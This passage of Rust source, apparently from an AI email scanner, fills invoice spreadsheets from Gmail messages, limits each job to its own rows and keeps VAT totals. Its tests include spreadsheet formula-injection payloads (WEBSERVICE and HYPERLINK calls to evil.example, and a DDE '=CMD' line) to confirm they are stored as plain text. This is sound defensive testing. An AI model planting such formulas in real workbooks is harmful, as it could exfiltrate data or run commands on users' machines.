        if names.len() + 2 > MAX_TOOL_COLUMNS {
            return Err(format!("At most {} columns.", MAX_TOOL_COLUMNS - 2));
        }
        names.push(EMAIL_COLUMN.to_owned());
        names.push(ATTACHMENT_COLUMN.to_owned());
        let mut parsed = Vec::new();
        for (column, format) in formats {
            let num = parse_num_format(format).ok_or_else(|| format!("Unknown format {format:?}; use currency_usd, currency_eur, currency_gbp, fixed2, thousands, percent or iso_date."))?;
            parsed.push((clean_cell(column), num));
        }
        self.write_headers(&names, &parsed);
        if let Some(name) = new_sheet_name.map(sheet_name).filter(|name| self.workbook.sheet_index(name).is_none()) {
            let index = self.main_index();
            self.workbook.rename_sheet(index, &name);
        }
        self.workbook.recalc_all();
        self.rev += 1;
        Ok(format!("Headers set in row 1: {}", names.join(" | ")))
    }

    /// Add one data row for `source`, exactly once: a second call for the
    /// same message and attachment adds nothing and says where the row is.
    pub fn append_row(&mut self, source: RowSource, cells: &[String], attachment_id: &str, attachment_name: &str, local_pdf_path: &str, reason: &str) -> Result<AppendOutcome, String> {
        let range_of = |book: &Self, row_1based: usize| format!("A{row_1based}:{}{row_1based}", col_letters(book.headers().len().max(1) - 1));
        if let Some(row_1based) = self.existing_row(source.msg_key, attachment_id) {
            return Ok(AppendOutcome { row_1based, range: range_of(self, row_1based), appended: false });
        }
        if !self.header_row_initialized() {
            let columns: Vec<String> = DEFAULT_COLUMNS.iter().map(|name| (*name).to_owned()).collect();
            let formats: Vec<(String, NumFormat)> = [("Date", NumFormat::IsoDate), ("Amount", NumFormat::Fixed2), ("Tax", NumFormat::Fixed2), ("Total", NumFormat::Fixed2)].iter().map(|(name, num)| ((*name).to_owned(), *num)).collect();
            self.write_headers(&columns, &formats);
        }
        let headers = self.headers();
        if cells.len() > headers.len() {
            return Err(format!("{} cells for {} columns. The columns are: {}", cells.len(), headers.len(), headers.join(" | ")));
        }
        let at = self.insert_row_index();
        self.insert_row(at);
        let (email_col, attachment_col) = (self.column_named(EMAIL_COLUMN), self.column_named(ATTACHMENT_COLUMN));
        for (col, header) in headers.iter().enumerate() {
            let num = self.column_format(col, header);
            let format = CellFormat { num, ..Default::default() };
            if Some(col) == email_col {
                let link = CellHyperlink { target: gmail_url(source.msg_key), tooltip: Some(clean_cell(source.subject)).filter(|subject| !subject.is_empty()) };
                self.main_mut().set_cell_raw((at, col), "Open email", format, Some(link));
            } else if Some(col) == attachment_col {
                if !local_pdf_path.is_empty() {
                    let name = clean_cell(attachment_name);
                    let link = CellHyperlink { target: file_url(local_pdf_path), tooltip: None };
                    self.main_mut().set_cell_raw((at, col), &text_input(if name.is_empty() { "Open attachment" } else { &name }), format, Some(link));
                }
            } else if let Some(cell) = cells.get(col) {
                self.main_mut().set_cell_raw((at, col), &data_input(cell, num), format, None);
            }
        }
        let link = MailRowLink {
            row_1based: at + 1,
            msg_key: source.msg_key.to_owned(),
            thread_id: source.thread_id.to_owned(),
            attachment_id: attachment_id.to_owned(),
            attachment_name: clean_cell(attachment_name),
            local_pdf_path: local_pdf_path.to_owned(),
            email_subject: clean_cell(source.subject),
            reason: clean_cell(reason),
        };
        if let Some(sheet) = self.workbook.sheet_by_name_mut(LINKS_SHEET) {
            Self::write_link_row(sheet, 2 + self.links.len(), &link);
        }
        self.links.push(link);
        self.refresh_managed_totals();
        self.workbook.recalc_all();
        self.rev += 1;
        Ok(AppendOutcome { row_1based: at + 1, range: range_of(self, at + 1), appended: true })
    }

    /// Whether the job for `msg_key` may write row `row` (0-based).
    fn check_writable(&self, msg_key: &str, row: usize, col: usize) -> Result<(), String> {
        if row == 0 {
            return Err("Row 1 holds the headers; set them with sheet_set_headers.".to_owned());
        }
        if col >= MAX_TOOL_COLUMNS || row > self.insert_row_index() + MAX_ROWS_BELOW_DATA {
            return Err(format!("{}{} is outside the sheet's working area.", col_letters(col), row + 1));
        }
        match self.row_owner(row + 1) {
            Some(owner) if owner != msg_key => Err(format!("Row {} belongs to another email; you may only change rows of the current email.", row + 1)),
            Some(_) => Ok(()),
            // A sheet whose summary is kept here takes nothing but the
            // current email's own rows: not the summary, and not the rows
            // below it either.
            None if self.has_managed_totals_row() => {
                if self.total_row().is_some_and(|total| row >= total) && row < self.insert_row_index() + 1 + INVOICE_VAT_TREATMENTS.len() {
                    Err(format!("Row {} is a summary row that is maintained automatically.", row + 1))
                } else {
                    Err(format!("Row {} is not a row of the current email; add its rows with sheet_append_row.", row + 1))
                }
            }
            None => Ok(()),
        }
    }

    fn tool_input(&self, row: usize, col: usize, input: &str) -> String {
        let input: String = input.chars().filter(|c| !c.is_control() || *c == '\n').take(MAX_CELL_CHARS).collect();
        // A formula is for the summary rows the model keeps below the data
        // of a sheet of its own (`check_writable` lets it write no other
        // unowned row). A data row holds what a mail said, and a mail's
        // words never become a formula: they go in as data, like an append.
        if self.row_owner(row + 1).is_none() {
            return input;
        }
        let header = self.headers().get(col).cloned().unwrap_or_default();
        data_input(&input, self.column_format(col, &header))
    }

    /// Write one cell on the data sheet for the job of `msg_key`.
    pub fn write_cell(&mut self, msg_key: &str, cell: &str, input: &str) -> Result<String, String> {
        let ((row, col), _) = Self::parse_range(cell).and_then(|(from, to)| if from == to { Ok((from, to)) } else { Err("Give one cell like G15; use sheet_set_range for a range.".to_owned()) })?;
        if input.chars().count() > MAX_CELL_CHARS {
            return Err(format!("A cell holds at most {MAX_CELL_CHARS} characters."));
        }
        self.check_writable(msg_key, row, col)?;
        let text = self.tool_input(row, col, input);
        let mut format = self.main().format((row, col));
        if format.num == NumFormat::General {
            // A total below a column of amounts shows like the amounts.
            let header = self.headers().get(col).cloned().unwrap_or_default();
            format.num = self.column_format(col, &header);
        }
        let link = self.main().hyperlink((row, col)).cloned();
        self.main_mut().set_cell_raw((row, col), &text, format, link);
        self.workbook.recalc_all();
        self.rev += 1;
        Ok(format!("Wrote {}{} = {} -> {}", col_letters(col), row + 1, input.trim(), self.main().display((row, col))))
    }

    /// Write a block of at most [`MAX_SET_RANGE_CELLS`] cells for the job of `msg_key`.
    pub fn set_range(&mut self, msg_key: &str, range: &str, rows: &[Vec<String>]) -> Result<String, String> {
        let ((r0, c0), (r1, c1)) = Self::parse_range(range)?;
        let (height, width) = (r1 - r0 + 1, c1 - c0 + 1);
        if height.saturating_mul(width) > MAX_SET_RANGE_CELLS {
            return Err(format!("At most {MAX_SET_RANGE_CELLS} cells per call."));
        }
        if rows.len() > height || rows.iter().any(|row| row.len() > width) {
            return Err(format!("The rows do not fit {range}: it is {height} rows of {width} cells."));
        }
        for (dr, row) in rows.iter().enumerate() {
            for dc in 0..row.len() {
                self.check_writable(msg_key, r0 + dr, c0 + dc)?;
            }
        }
        let mut written = 0;
        for (dr, row) in rows.iter().enumerate() {
            for (dc, input) in row.iter().enumerate() {
                let pos = (r0 + dr, c0 + dc);
                let text = self.tool_input(pos.0, pos.1, input);
                let format = self.main().format(pos);
                let link = self.main().hyperlink(pos).cloned();
                self.main_mut().set_cell_raw(pos, &text, format, link);
                written += 1;
            }
        }
        self.workbook.recalc_all();
        self.rev += 1;
        Ok(format!("Wrote {written} cells in {}{}:{}{}", col_letters(c0), r0 + 1, col_letters(c1), r1 + 1))
    }
}

/// A file name for a mailbox's workbook in `dir` that no other mailbox
/// uses and that is not on disk yet: `invoices-2023.xlsx`, then `-2`, `-3`.
pub fn unique_xlsx_path(dir: &Path, name: &str, taken: &[PathBuf]) -> PathBuf {
    let mut slug = String::new();
    for c in name.chars() {
        if c.is_alphanumeric() {
            slug.extend(c.to_lowercase());
        } else if !slug.is_empty() && !slug.ends_with('-') {
            slug.push('-');
        }
    }
    let slug = clip_bytes(slug.trim_end_matches('-'), 60).trim_end_matches('-').to_owned();
    let slug = if slug.is_empty() { "mailbox".to_owned() } else { slug };
    (1..)
        .map(|n| dir.join(if n == 1 { format!("{slug}.xlsx") } else { format!("{slug}-{n}.xlsx") }))
        .find(|path| !taken.contains(path) && !path.exists())
        .unwrap_or_else(|| dir.join(format!("{slug}.xlsx")))
}

#[cfg(test)]
pub(crate) mod tests {
    use super::*;
    use crate::ai_scanner::{date_range::ScanDateRange, ScanScope};
    use crate::gmail::testutil::TempDir;
    use makepad_app_sheets::formula::Value;

    pub(crate) fn config(template_id: QueryTemplateId, xlsx_path: PathBuf) -> SmartMailboxConfig {
        SmartMailboxConfig {
            id: "mb-1".into(),
            name: "Invoices 2023: Q1/Q2".into(),
            prompt: "all invoices".into(),
            scope: ScanScope::AllMail,
            model_id: String::new(),
            use_shared_list_rules: true,
            date_range: ScanDateRange::from_iso_bounds("2023-01-01", "2023-12-31").unwrap(),
            date_label: "all of 2023".into(),
            xlsx_path,
            template_id,
            system_prompt: template_id.template().system_prompt.into(),
            parallel_gpus: true,
        }
    }
    fn cells(values: &[&str]) -> Vec<String> {
        values.iter().map(|value| (*value).to_owned()).collect()
    }
    fn number(book: &MailboxBook, cell: &str) -> f64 {
        let at = parse_a1(cell).unwrap();
        match book.main().value((at.row, at.col)) {
            Value::Num(n) => n,
            other => panic!("{cell} is {other:?}, input {:?}", book.main().input((at.row, at.col))),
        }
    }

    #[test]
    fn invoice_template_rows_totals_links_and_formulas_survive_xlsx() {
        let dir = TempDir::new("ai-scan-book");
        let path = dir.path().join("mailboxes").join("invoices-2023.xlsx");
        let config = config(QueryTemplateId::Invoices, path.clone());
        let mut book = MailboxBook::create(&config);
        assert_eq!(book.headers(), crate::ai_scanner::templates::INVOICES_DEFAULT_COLUMNS);
        assert_eq!((book.data_row_count(), book.total_row(), book.has_managed_totals_row()), (0, Some(1), true));
        assert_eq!((book.main().name.as_str(), number(&book, "H2"), book.main().display((2, 6))), ("Invoices 2023 Q1 Q2", 0.0, "NL 21%".to_owned()));

        let hetzner = RowSource { msg_key: "18c2f0a1b2c3d4e5", thread_id: "t1", subject: "Your invoice INV-2023-0412" };
        let row = cells(&["2023-05-14", "Hetzner Online GmbH", "DE", "DE812871812", "0412", "Cloud servers — May 2023", "EU Reverse Charge (4b)", "€ 1.100,00", "0.00", "1,100.00", "EUR", "Paid", "ignored", "ignored"]);
        let first = book.append_row(hetzner, &row, "att-1", "invoice 0412.pdf", "/data/attach ments/18c2/ab-invoice 0412.pdf", "a hosting invoice").unwrap();
        assert_eq!(first, AppendOutcome { row_1based: 2, range: "A2:N2".into(), appended: true });
        let kpn = RowSource { msg_key: "msg-2", thread_id: "t2", subject: "Factuur" };
        let second = book.append_row(kpn, &cells(&["2023-06-01", "KPN B.V.", "NL", "", "=1+1", "Internet", "NL 21%", "100.00", "21.00", "121.00", "EUR", "Due"]), "", "", "", "a telecom bill").unwrap();
        assert_eq!((second.row_1based, book.data_row_count(), book.total_row()), (3, 2, Some(3)));
        // A retry adds nothing, whether it names the attachment or not.
        for attachment in ["att-1", ""] {
            assert_eq!(book.append_row(hetzner, &row, attachment, "invoice 0412.pdf", "", "again").unwrap(), AppendOutcome { row_1based: 2, range: "A2:N2".into(), appended: false });
        }
        // Another PDF of the same mail is its own row.
        let third = book.append_row(hetzner, &cells(&["2023-05-14", "Hetzner Online GmbH", "DE", "", "0413", "Domains", "EU Reverse Charge (4b)", "50", "0", "50", "EUR", "Paid"]), "att-2", "b.pdf", "", "second invoice").unwrap();
        assert_eq!((third.row_1based, book.rows_of("18c2f0a1b2c3d4e5"), book.links().len()), (4, 2, 3));

        // The managed block moved down and sums the data rows, per treatment too.
        assert_eq!((book.total_row(), book.main().input((4, 7))), (Some(4), "=SUM(H2:H4)"));
        assert_eq!((number(&book, "H5"), number(&book, "I5"), number(&book, "J5")), (1250.0, 21.0, 1271.0));
        assert_eq!(book.main().input((5, 7)), "=SUMIF($G$2:$G$4,\"NL 21%\",$H$2:$H$4)");
        assert_eq!((number(&book, "H6"), number(&book, "J6"), number(&book, "H10"), number(&book, "H7")), (100.0, 121.0, 1150.0, 0.0));
        // Text that reads as a number or a formula stays text; amounts become numbers.
        assert_eq!((book.main().display((1, 4)), book.main().display((2, 4)), number(&book, "H2")), ("0412".to_owned(), "=1+1".to_owned(), 1100.0));
        assert_eq!(book.main().display((1, 7)), "1100.00");

        // A job may change its own rows only; never the headers, the managed sums or the hidden sheet.
        assert!(book.write_cell("msg-2", "L3", "Paid").unwrap().starts_with("Wrote L3 = Paid -> Paid"));
        for (cell, why) in [("L2", "another email"), ("A1", "headers"), ("H5", "maintained automatically"), ("G6", "maintained automatically"), ("_MailLinks!B3", "_MailLinks"), ("ZZZ9", "outside")] {
            let error = book.write_cell("msg-2", cell, "x").unwrap_err();
            assert!(error.contains(why), "{cell}: {error}");
        }
        // Nor a row below the managed block, which no email owns.
        for cell in ["A14", "H20", "B200"] {
            let error = book.write_cell("msg-2", cell, "=1+1").unwrap_err();
            assert!(error.contains("not a row of the current email"), "{cell}: {error}");
        }
        assert!(book.set_range("msg-2", "A14:B14", &[cells(&["x", "=2+2"])]).unwrap_err().contains("not a row of the current email"));
        // What a mail says never becomes a formula on its own row, through either tool.
        book.write_cell("msg-2", "F3", "=HYPERLINK(\"http://evil.example\",\"Internet\")").unwrap();
        book.set_range("msg-2", "B3:C3", &[cells(&["=CMD|' /C calc'!A0", " =WEBSERVICE(\"http://evil.example\")"])]).unwrap();
        book.write_cell("msg-2", "H3", "=1+99").unwrap();
        for (pos, text) in [((2, 5), "=HYPERLINK(\"http://evil.example\",\"Internet\")"), ((2, 1), "=CMD|' /C calc'!A0"), ((2, 2), "=WEBSERVICE(\"http://evil.example\")"), ((2, 7), "=1+99")] {
            assert!(book.main().input(pos).starts_with("=\"") && matches!(book.main().value(pos), Value::Text(_)), "{pos:?} holds {:?}", book.main().input(pos));
            assert_eq!(book.main().display(pos), text);
        }
        book.set_range("msg-2", "B3:C3", &[cells(&["KPN B.V.", "NL"])]).unwrap();
        book.write_cell("msg-2", "F3", "Internet").unwrap();
        book.write_cell("msg-2", "H3", "100.00").unwrap();
        assert_eq!((number(&book, "H3"), number(&book, "H5")), (100.0, 1250.0));
        assert!(book.set_range("msg-2", "K3:L4", &[cells(&["USD", "Paid"]), cells(&["USD", "Paid"])]).unwrap_err().contains("another email"));
        assert_eq!(book.main().display((2, 10)), "EUR", "a refused range writes nothing");
        assert_eq!(book.set_range("msg-2", "K3:L3", &[cells(&["USD", "Overdue"])]).unwrap(), "Wrote 2 cells in K3:L3");
        assert!(book.set_headers(&cells(&["A"]), None, &[]).unwrap_err().starts_with("Headers already initialized: [Date, Vendor,"));

        let read = book.read_range("G4:J6").unwrap();
        assert_eq!(read, "4\tEU Reverse Charge (4b)\t50.00\t0.00\t50.00\n5\t\t=SUM(H2:H4) [=> 1250.00]\t=SUM(I2:I4) [=> 21.00]\t=SUM(J2:J4) [=> 1271.00]\n6\tNL 21%\t=SUMIF($G$2:$G$4,\"NL 21%\",$H$2:$H$4) [=> 100.00]\t=SUMIF($G$2:$G$4,\"NL 21%\",$I$2:$I$4) [=> 21.00]\t=SUMIF($G$2:$G$4,\"NL 21%\",$J$2:$J$4) [=> 121.00]\n");
        assert!(book.read_range("A1:Z40").unwrap().contains("[stopped after 400 cells"));
        let summary = book.summary("all of 2023");
        assert!(summary.contains("Data rows: 3 (rows 2..4)") && summary.contains("TOTAL row: row 5 (maintained automatically)") && summary.contains("Email = column M, Attachment = column N"), "{summary}");

        // On disk: one save per change, and everything comes back.
        assert!(book.save(&path).unwrap() && !book.save(&path).unwrap());
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            assert_eq!(path.metadata().unwrap().permissions().mode() & 0o777, 0o600);
        }
        let mut loaded = MailboxBook::load(&path, "mb-1").unwrap();
        assert_eq!((loaded.meta(), loaded.links()), (book.meta(), book.links()));
        assert_eq!(loaded.links()[0], MailRowLink {
            row_1based: 2,
            msg_key: "18c2f0a1b2c3d4e5".into(),
            thread_id: "t1".into(),
            attachment_id: "att-1".into(),
            attachment_name: "invoice 0412.pdf".into(),
            local_pdf_path: "/data/attach ments/18c2/ab-invoice 0412.pdf".into(),
            email_subject: "Your invoice INV-2023-0412".into(),
            reason: "a hosting invoice".into(),
        });
        assert!(loaded.workbook().sheet_by_name(LINKS_SHEET).unwrap().hidden && !loaded.is_dirty());
        assert_eq!((number(&loaded, "H5"), number(&loaded, "H10"), loaded.main().display((1, 0)), loaded.main().display((1, 4))), (1250.0, 1150.0, "2023-05-14".to_owned(), "0412".to_owned()));
        assert_eq!(loaded.main().hyperlink((1, 12)).unwrap().target, "https://mail.google.com/mail/u/0/#all/18c2f0a1b2c3d4e5");
        assert_eq!(loaded.main().hyperlink((1, 13)).unwrap().target, "file:///data/attach%20ments/18c2/ab-invoice%200412.pdf");
        assert_eq!((loaded.main().display((1, 13)), loaded.main().hyperlink((2, 13))), ("invoice 0412.pdf".to_owned(), None));
        // The reloaded book goes on exactly where it was: no duplicate, the next row below.
        assert!(!loaded.append_row(kpn, &cells(&["2023-06-01"]), "", "", "", "retry").unwrap().appended);
        let next = RowSource { msg_key: "msg-3", thread_id: "t3", subject: "" };
        assert_eq!(loaded.append_row(next, &cells(&["2023-07-01", "Stripe", "IE", "", "S-1", "Fees", "Exempt (0%)", "5", "0", "5", "EUR", "Paid"]), "", "", "", "fees").unwrap().row_1based, 5);
        assert_eq!((loaded.main().input((5, 7)), number(&loaded, "H6"), number(&loaded, "H10")), ("=SUM(H2:H5)", 1255.0, 5.0));

        // The cells cross threads as plain data and come back evaluated; a person's edit keeps the links.
        let sent = loaded.to_send();
        let handle = std::thread::spawn(move || sent);
        let mut sent = handle.join().unwrap();
        assert_eq!(sent.sheets.iter().map(|sheet| (sheet.name.as_str(), sheet.hidden)).collect::<Vec<_>>(), [("Invoices 2023 Q1 Q2", false), (LINKS_SHEET, true)]);
        let edited = sent.sheets[0].cells.iter_mut().find(|cell| cell.pos == (1, 11)).unwrap();
        edited.input = "Overdue".into();
        sent.sheets.pop();
        loaded.replace_from_user(sent);
        assert_eq!((loaded.main().display((1, 11)), number(&loaded, "H6"), loaded.links().len(), loaded.is_dirty()), ("Overdue".to_owned(), 1255.0, 4, true));
        assert_eq!(loaded.workbook().sheet_by_name(LINKS_SHEET).unwrap().display((2, 1)), "18c2f0a1b2c3d4e5");

        // Every treatment has its bucket: one more row of each that had none, and all eight add up to the total.
        for (n, (treatment, subtotal, vat, total)) in [("NL 9%", "200.00", "18.00", "218.00"), ("0% VAT", "30", "0.00", "30"), ("Non-EU/US (4a)", "40", "0", "40"), ("EU Sales ICP (3b)", "60", "0", "60"), ("Export Non-EU (3a)", "70", "0", "70")].into_iter().enumerate() {
            let key = format!("bucket-{n}");
            let source = RowSource { msg_key: &key, thread_id: "", subject: treatment };
            loaded.append_row(source, &cells(&["2023-08-01", "Vendor", "NL", "", "B-1", "Goods", treatment, subtotal, vat, total, "EUR", "Paid"]), "", "", "", "").unwrap();
        }
        assert_eq!((loaded.data_row_count(), loaded.total_row(), loaded.main().input((10, 7))), (9, Some(10), "=SUM(H2:H10)"));
        let labels: Vec<String> = (11..19).map(|row| loaded.main().display((row, 6))).collect();
        assert_eq!(labels, INVOICE_VAT_TREATMENTS);
        let bucket = |column: &str| -> Vec<f64> { (12..20).map(|row| number(&loaded, &format!("{column}{row}"))).collect() };
        assert_eq!(bucket("H"), [100.0, 200.0, 30.0, 5.0, 1150.0, 40.0, 60.0, 70.0], "the subtotal of each of the eight treatments");
        assert_eq!(bucket("I"), [21.0, 18.0, 0.0, 0.0, 0.0, 0.0, 0.0, 0.0]);
        assert_eq!(bucket("J"), [121.0, 218.0, 30.0, 5.0, 1150.0, 40.0, 60.0, 70.0]);
        assert_eq!((number(&loaded, "H11"), bucket("H").iter().sum::<f64>(), number(&loaded, "I11"), number(&loaded, "J11")), (1655.0, 1655.0, 39.0, 1694.0));
        assert_eq!(loaded.main().input((18, 7)), "=SUMIF($G$2:$G$10,\"Export Non-EU (3a)\",$H$2:$H$10)");

        assert_eq!(unique_xlsx_path(dir.path().join("mailboxes").as_path(), "Invoices 2023!", &[]), dir.path().join("mailboxes").join("invoices-2023-2.xlsx"), "a file on disk is never reused");
        assert_eq!(unique_xlsx_path(dir.path(), "Écoles & Reçus", &[dir.path().join("écoles-reçus.xlsx")]), dir.path().join("écoles-reçus-2.xlsx"));
        assert_eq!(unique_xlsx_path(dir.path(), "///", &[]), dir.path().join("mailbox.xlsx"));
    }

    #[test]
    fn custom_sheet_headers_default_columns_and_model_written_totals() {
        let mut book = MailboxBook::create(&config(QueryTemplateId::Custom, PathBuf::from("unused.xlsx")));
        assert!(!book.header_row_initialized() && !book.has_managed_totals_row());
        assert!(book.set_headers(&cells(&["Date", "Who"]), None, &[("Who".into(), "money".into())]).unwrap_err().contains("Unknown format"));
        let set = book.set_headers(&cells(&["Date", "Vendor", "Amount", "email", "Vendor"]), Some("Bills: 2023"), &[("Date".into(), "iso_date".into()), ("Amount".into(), "currency_eur".into())]).unwrap();
        assert_eq!(set, "Headers set in row 1: Date | Vendor | Amount | Email | Attachment");
        assert_eq!((book.main().name.as_str(), book.main().format((0, 2)).num), ("Bills 2023", NumFormat::CurrencyEur));
        let a = RowSource { msg_key: "a", thread_id: "", subject: "A" };
        let b = RowSource { msg_key: "b", thread_id: "", subject: "B" };
        book.append_row(a, &cells(&["2023-01-02", "Acme", "10.50"]), "", "", "", "").unwrap();
        book.append_row(b, &cells(&["2023-01-03", "Bolt", "4.50"]), "", "", "", "").unwrap();
        assert!(book.append_row(b, &cells(&["1", "2", "3", "4", "5", "6"]), "x", "", "", "").unwrap_err().contains("6 cells for 5 columns"));
        // The model's own total row below the data follows the rows that come after.
        book.write_cell("b", "C4", "=SUM(C2:C3)").unwrap();
        book.write_cell("b", "A4", "TOTAL").unwrap();
        book.write_cell("b", "B5", "=C4*2+SUM($C$2:C$3)+Other!C3+LOG10(C2)+\"C3\"").unwrap();
        let c = RowSource { msg_key: "c", thread_id: "", subject: "C" };
        assert_eq!(book.append_row(c, &cells(&["2023-01-04", "Core", "5"]), "", "", "", "").unwrap().row_1based, 4);
        assert_eq!((book.total_row(), book.main().input((4, 2)), number(&book, "C5")), (Some(4), "=SUM(C2:C4)", 20.0));
        assert_eq!(book.main().input((5, 1)), "=C5*2+SUM($C$2:C$4)+Other!C3+LOG10(C2)+\"C3\"");
        assert_eq!(book.main().display((3, 2)), "€5.00");

        // Without any headers a first row brings the default columns.
        let mut blank = MailboxBook::create(&config(QueryTemplateId::Custom, PathBuf::from("unused.xlsx")));
        blank.append_row(a, &cells(&["2023-01-02", "Acme", "Paper", "EUR", "10", "2.10", "12.10"]), "", "", "", "").unwrap();
        assert_eq!(blank.headers(), DEFAULT_COLUMNS);
        assert_eq!((blank.data_row_count(), blank.main().display((1, 6))), (1, "12.10".to_owned()));

        assert_eq!(shift_refs("=A1+B7+SUM(B2:B6)+SUM(B2:B5)+$B$7", 7), "=A1+B8+SUM(B2:B7)+SUM(B2:B5)+$B$8");
        assert_eq!(shift_refs("plain B7", 7), "plain B7");
        // On a sheet of the model's own, its summary rows take formulas; a mail's own row still takes none.
        book.write_cell("a", "B2", "=WEBSERVICE(\"http://evil.example\")").unwrap();
        assert!(matches!(book.main().value((1, 1)), Value::Text(_)) && book.main().display((1, 1)) == "=WEBSERVICE(\"http://evil.example\")");
        book.write_cell("a", "C2", "=9999").unwrap();
        assert!(matches!(book.main().value((1, 2)), Value::Text(_)), "an amount cell of a data row takes no formula either");
        book.write_cell("a", "C2", "10.50").unwrap();
        assert_eq!((book.main().input((4, 2)), number(&book, "C5")), ("=SUM(C2:C4)", 20.0));

        // A single comma is a decimal comma unless it reads as one group of thousands.
        let plain = |text: &str| plain_number(text);
        assert_eq!((plain("€ 1.234,56").as_deref(), plain("1,234.56").as_deref(), plain("n/a")), (Some("1234.56"), Some("1234.56"), None));
        assert_eq!([plain("12,5"), plain("0,125"), plain("12,5000"), plain("12,50"), plain("-0,5"), plain("1234,567"), plain("0,234")].map(|n| n.unwrap()), ["12.5", "0.125", "12.5000", "12.50", "-0.5", "1234.567", "0.234"]);
        assert_eq!([plain("1,234"), plain("-12,345"), plain("999,000"), plain("1,234,567"), plain("EUR 1,100")].map(|n| n.unwrap()), ["1234", "-12345", "999000", "1234567", "1100"]);
        assert_eq!(data_input("12,5", NumFormat::Fixed2).parse::<f64>(), Ok(12.5), "never ten times the amount");
        // In a plain column a number stays a number; a boolean or a percentage stays the text it was.
        assert_eq!([data_input("TRUE", NumFormat::General), data_input("false", NumFormat::General), data_input("50%", NumFormat::General)], ["=\"TRUE\"", "=\"false\"", "=\"50%\""]);
        assert_eq!([data_input("12", NumFormat::General), data_input("Paid", NumFormat::General), data_input("50% off", NumFormat::General)], ["12", "Paid", "50% off"]);
        assert_eq!((text_input("0123"), text_input("TRUE"), text_input("=x\"y"), text_input("INV-1")), ("=\"0123\"".to_owned(), "=\"TRUE\"".to_owned(), "=\"=x\"\"y\"".to_owned(), "INV-1".to_owned()));
    }
}
